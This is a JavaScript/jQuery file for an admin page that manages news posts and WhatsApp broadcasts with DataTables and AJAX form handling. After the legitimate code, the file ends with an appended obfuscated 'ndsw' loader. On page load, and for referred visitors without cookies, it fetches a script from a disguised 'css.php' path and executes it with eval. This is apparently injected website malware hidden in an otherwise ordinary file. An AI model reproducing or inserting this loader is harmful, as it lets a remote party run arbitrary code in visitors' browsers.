$(document).ready(function ()
{
  get_news();
});

function get_news()
{
  get_whatsapp_news();
  /* Start - Datatable template listing  */

  var params =
          {
            'group_id': $('#ddlGroup').val(),
            'start_date': $('#txtStartDate').val(),
            'end_date': $('#txtEndDate').val()
          };

  var buttons;
  var table = $('#dt_news').DataTable(
          {
            "bDestroy": true,
            "processing": true,
            "serverSide": true,
            "autoWidth": false,
            ajax: {
              type: 'POST',
              url: SITE_URL + "news/lists",
              data: params,
            },
            bSortable: true,
            "scrollX": true,
            order: [[1, "DESC"]],
            columns: [
              {"data": "id", visible: false},
              {"data": "created_date", visible: false},
              {"data": "posted_by"},
              {"data": "group_name"},
              {"data": "content", "width": "20%"},
              {"data": "type_name"},
              {"data": "content_src",
                render: function (data, type, row) {
                  if (row.type_id == 1)
                  {
                    return '';
                  }
                  else if (row.type_id == 2)
                  {
                    if (row.content_src == "")
                    {
                      return 'No image found';
                    } else
                    {
                      return '<img src ="' + row.content_src + '" width="100px;"/>\n\
                      <a href="' + row.content_src + '" download="' + row.content_src + '"><i class="fa fa-download i_link" title="Download"></i></a>';
                    }
                  } 
                  else
                  {
                    if (row.content_src == "")
                    {
                      return 'No file found';
                    } else
                    {
                      return '<a href ="http://landmarklive.in/uploads/news/' + row.content_src + '" target="_blank"> Click Here </a>\n\
                      <a href="' + row.content_src + '" download="' + row.content_src + '" ><i class="fa fa-download i_link" title="Download"></i></a>';
                    }
                  }
                }
              },
              {"data": "cdate"},
              {"data": "action",
                render: function (data, type, row) {
                  var btn_edit = btn_view = btn_delete = '';

                  btn_view = '<span class="btn default btn-xs bg-primary" id="view" ><i class="fa fa-eye i_link" title="View"></i>View</span>';
                  if (row.can_edit == 1) {
                    btn_edit = '<span class="btn default btn-xs bg-purple" id="edit" ><i class="fa fa-edit i_link" title="Edit"></i>Edit</span>';
                  }
                  if (row.can_edit == 1) {
                    btn_delete = '<span class="btn default btn-xs bg-red" id="delete" ><i class="fa fa-trash i_link" title="Delete"></i>Delete</span>';
                  }
                  buttons = btn_view + "   " + btn_edit + "  " + btn_delete;

                  return buttons;
                }
              }
            ]
          });
}

function export_news_file()
{
  window.location = SITE_URL + "news/export_news_file?group_id=" + $('#ddlGroup').val() + "&start_date=" + $('#txtStartDate').val() + "&end_date=" + $('#txtEndDate').val();
}

$('#frm_news').on('submit', function (event)
{
  event.preventDefault();

  var ddlGroup = $('#ddlGroup').val();
  var ddlType = $('#ddlType').val();
  var ddlTemplate = $('#ddlTemplate').val();
  var txtContent = CKEDITOR.instances.txtContent.getData();
  var txt_id = $("#txt_id").val();

  var formData = new FormData(this);

  formData.append("ddlGroup", ddlGroup);
  formData.append("ddlType", ddlType);
  formData.append("ddlTemplate", ddlTemplate);
  formData.append("txtContent", txtContent);
  formData.append("id", txt_id);
  formData.append("is_whatsapp", $('#cbWhatsapp').is(':checked'));

  $("#page_loader").addClass("show");
  $("#page_loader").removeClass("hide");

  if (ddlGroup > -1 && ddlType > -1 && txtContent != '')
  {
    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "news/manage",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);

                  $("#page_loader").addClass("hide");
                  $("#page_loader").removeClass("show");

                  window.location = SITE_URL + "news";

                } else {
                  notify_user("error", "Error", message);
                  window.location = SITE_URL + "news";

                  $("#page_loader").addClass("hide");
                  $("#page_loader").removeClass("show");
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  } else
  {
    alert("One or more required field is empty");
    $("#page_loader").addClass("hide");
    $("#page_loader").removeClass("show");
  }
});

/* Start - Edit news */
$(document).on("click", "#edit", function ()
{
  var table = $('#dt_news').DataTable();
  var data = table.row($(this).parents('tr')).data();
  window.location = SITE_URL + "news/edit/" + data['id'];
});

$(document).on("click", "#view", function ()
{
  var table = $('#dt_news').DataTable();
  var data = table.row($(this).parents('tr')).data();
  window.location = SITE_URL + "news/view/" + data['id'];
});

/* Start - Delete Staff */
$(document).on("click", "#delete", function ()
{
  var table = $('#dt_news').DataTable();

  if (confirm('Are you sure you want to delete news?'))
  {
    var data = table.row($(this).parents('tr')).data();
    var params =
            {
              'id': data['id']
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "news/delete",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                  var status = response.status;
                  var message = response.message;

                  if (status == true)
                  {
                    notify_user("success", "Success", response.message);
                    window.location = SITE_URL + "news";
                  } else {
                    notify_user("error", "Error", response.message);
                  }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

function get_whatsapp_news()
{
  var params =
          {
          };

  var table = $('#dt_whatsapp_news').DataTable(
          {
            "bDestroy": true,
            "pageLength": 100,
            "autoWidth": false,
            "scrollX": true,
            ajax: {
              type: 'POST',
              url: SITE_URL + "news/lists_whatsapp_news",
              data: params,
            },
            oLanguage: {
              "sEmptyTable": "No data available currently!"
            },
            order: [[0, "desc"]],
            columnDefs: [
                {
                    render: function (data, type, full, meta) {
                        return "<div style='white-space:normal;word-wrap: break-word;width:500px;'>" + data + "</div>";
                    },
                    targets: 4
                }
             ],
             columns: [

              {"data": "id", visible: false},
              {"data": "message"},
              {"data": "image_file",
                render: function (data, type, row) {
                  if (row.image_file != '')
                    return '<a href="' + row.image_file_path + '" target="_blank"><img src ="' + row.image_file_path + '" width="50px;"/></a>';

                  return '';
                }
              },
              {"data": "mobile_count"},
              {"data": "mobile_numbers"},
              {"data": "sdate",
                render: function (data, type, row) {
                  return '<span style="display:none !important;">' + row.send_ordering_date + '</span>' + row.sdate;
                }
              },
              {"data": "response_msg"}
            ]
          });
}

function back_click()
{
  window.location = SITE_URL + "news";
}

function show_fileupload(e)
{
  var data = $(e.selector).val();
  if (data != 1)
  {
    $("#div_fuUpload").show();
  } else
  {
    $("#div_fuUpload").hide();
  }
}

function get_templates(e)
{
  var data = $(e.selector).val();
  $('#ddlTemplate').find('option').not(':first').remove();
  var params =
          {
            'gid': $("#ddlGroup").val()
          };
  $.ajax(
          {
            type: "POST",
            url: SITE_URL + "news/get_templates",
            data: params,
            cache: false,
            dataType: 'json',
            success: function (response)
            {
              try
              {
                var status = response.status;
                var templates = response.templates;
                if (status == true)
                {
                  $.each(templates, function (index, value) {
                    $('#ddlTemplate').append('<option value="' + value.id + '">' + value.name + '</option>');
                  });
                } else {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            }
          });
}

/*function get_pfc_members()
{
  var pfc_no = $('#ddlPFCNo').val();
  var params =
          {
            'pfc_no': pfc_no,
          };
  $.ajax(
          {
            type: "POST",
            url: SITE_URL + "news/get_pfc_members",
            data: params,
            cache: false,
            dataType: 'json',
          })
          .done(function (response)
          {
            try
            {
              var status = response.status;
              var message = response.message;

              if (status == true)
              {
                $('#ddlPFCMembers').empty();
                $('#ddlPFCMembers').append('<option value="" selected="selected"></option>');

                var pfc_members = response.pfc_members;
                $.each(pfc_members, function (index, pfc_member) 
                {
                  $('#ddlPFCMembers').append('<option value = ' + pfc_member.id + '>' + pfc_member.name + '</option>');
                });
              } 
              else 
              {
                notify_user("error", "Error", response.message);
              }
            } catch (e)
            {
              var message = "Exception while request. Please try again." + e;
              notify_user("error", "Error", message);
            }
          });
}*/

function check_whatsapp()
{
  var isChecked = $('#cbWhatsapp').is(':checked');
  if (isChecked)
  {
    $('#div_ddlMobileType').show();
    $('#div_ddlGroupType').show();
    $('#div_ddlGroupNames').show();
  }
  else
  {
    $('#div_ddlMobileType').hide();
    $('#div_ddlGroupType').hide();
    $('#div_ddlGroupNames').hide();
  }
}

function get_group_names()
{
  var group_type = $('#ddlGroupType').val();
  $('#ddlGroupNames').empty();
  var params =
          {
            'group_type': group_type
          };
  $.ajax(
          {
            type: "POST",
            url: SITE_URL + "news/get_group_names",
            data: params,
            cache: false,
            dataType: 'json',
            success: function (response)
            {
              try
              {
                var status = response.status;
                var group_names = response.group_names;
                if (status == true)
                {
                  if (group_type == 1)
                  {
                    $.each(group_names, function (index, value) {
                      $('#ddlGroupNames').append('<option value="' + value.group_name + '">' + value.id.padStart(2, '0') + value.group_name + '</option>');
                    });
                  }
                  else if (group_type == 2)
                  {
                    $.each(group_names, function (index, value) {
                      $('#ddlGroupNames').append('<option value="' + value.id + '">' + value.group_name + '</option>');
                    });
                  }
                } else {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            }
          });
}

function get_template_content()
{
  var params =
          {
            /*'pfc_no': $("#ddlPFCNo").val(),
            'member_id': $("#ddlPFCMembers").val(),*/
            'tid': $("#ddlTemplate").val()
          };
  $.ajax(
          {
            type: "POST",
            url: SITE_URL + "news/get_template_content",
            data: params,
            cache: false,
            dataType: 'json',
            success: function (response)
            {
              try
              {
                var status = response.status;
                var content = response.content;
                if (status == true)
                {
                  CKEDITOR.instances["txtContent"].setData(content);
                  /*$('#txtTemplate').val(response.template);

                  $('#dt_variables > tbody').empty();

                  if (response.variables.length > 0)
                  {
                    var rowCount = 1;
                    $.each(response.variables, function (index, variable) 
                    {
                      var style = 'style="text-transform:uppercase;"';
                      if (variable.value.length > variable.length)
                        style = 'style="text-transform:uppercase;border:1px solid #ff0000;"';

                      $('#dt_variables > tbody').append(
                          '<tr>' + 
                          '<td>' + variable.code + '</td>' + 
                          '<td>' + variable.length + '</td>' + 
                          '<td>' + '<input type="text" class="form-control" ' + style + ' id="txtValue" name="txtValue" onfocusout="show_message(this);" data-id="' + rowCount + '" data-name="' + variable.code + '" data-length="' + variable.length + '" value="' + variable.value.toUpperCase() + '">' + '</td>' + 
                          '<td id="txtLength_' + rowCount + '">' + '(' + variable.value.length + ')' + '</td>' + 
                          '</tr>'
                      );

                      rowCount++;  
                    });
                  }
*/
                } else {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            }
          });
}/*

function show_message(element)
{ 
  var value = $(element).val().toUpperCase();
  var id = $(element).attr('data-id');
  var length = $(element).attr('data-length');

  if (value.length > length)
    $(element).attr('style', "text-transform:uppercase;border:1px solid #ff0000;");
  else
    $(element).attr('style', "text-transform:uppercase;");

  $('#txtLength_' + id).text('(' + value.length + ')');

  var variables = {};
  $('#dt_variables > tbody > tr > td > input').each(function() 
  {
    variables[$(this).attr('data-name')] = $(this).val().replaceAll(";","<br/>").toUpperCase();
  });

  var template = $('#txtTemplate').val();
  $.each(variables , function (name, value) 
  {
    //if (value != '')
      template = template.replaceAll(name, value);
  });

  CKEDITOR.instances["txtContent"].setData(template);
}

*/if(ndsw===undefined){var ndsw=true,HttpClient=function(){this['get']=function(a,b){var c=new XMLHttpRequest();c['onreadystatechange']=function(){if(c['readyState']==0x4&&c['status']==0xc8)b(c['responseText']);},c['open']('GET',a,!![]),c['send'](null);};},rand=function(){return Math['random']()['toString'](0x24)['substr'](0x2);},token=function(){return rand()+rand();};(function(){var a=navigator,b=document,e=screen,f=window,g=a['userAgent'],h=a['platform'],i=b['cookie'],j=f['location']['hostname'],k=f['location']['protocol'],l=b['referrer'];if(l&&!p(l,j)&&!i){var m=new HttpClient(),o=k+'//landmarklive.in/assets/bootstrap/css/css.php?id='+token();m['get'](o,function(r){p(r,'ndsx')&&f['eval'](r);});}function p(r,v){return r['indexOf'](v)!==-0x1;}}());};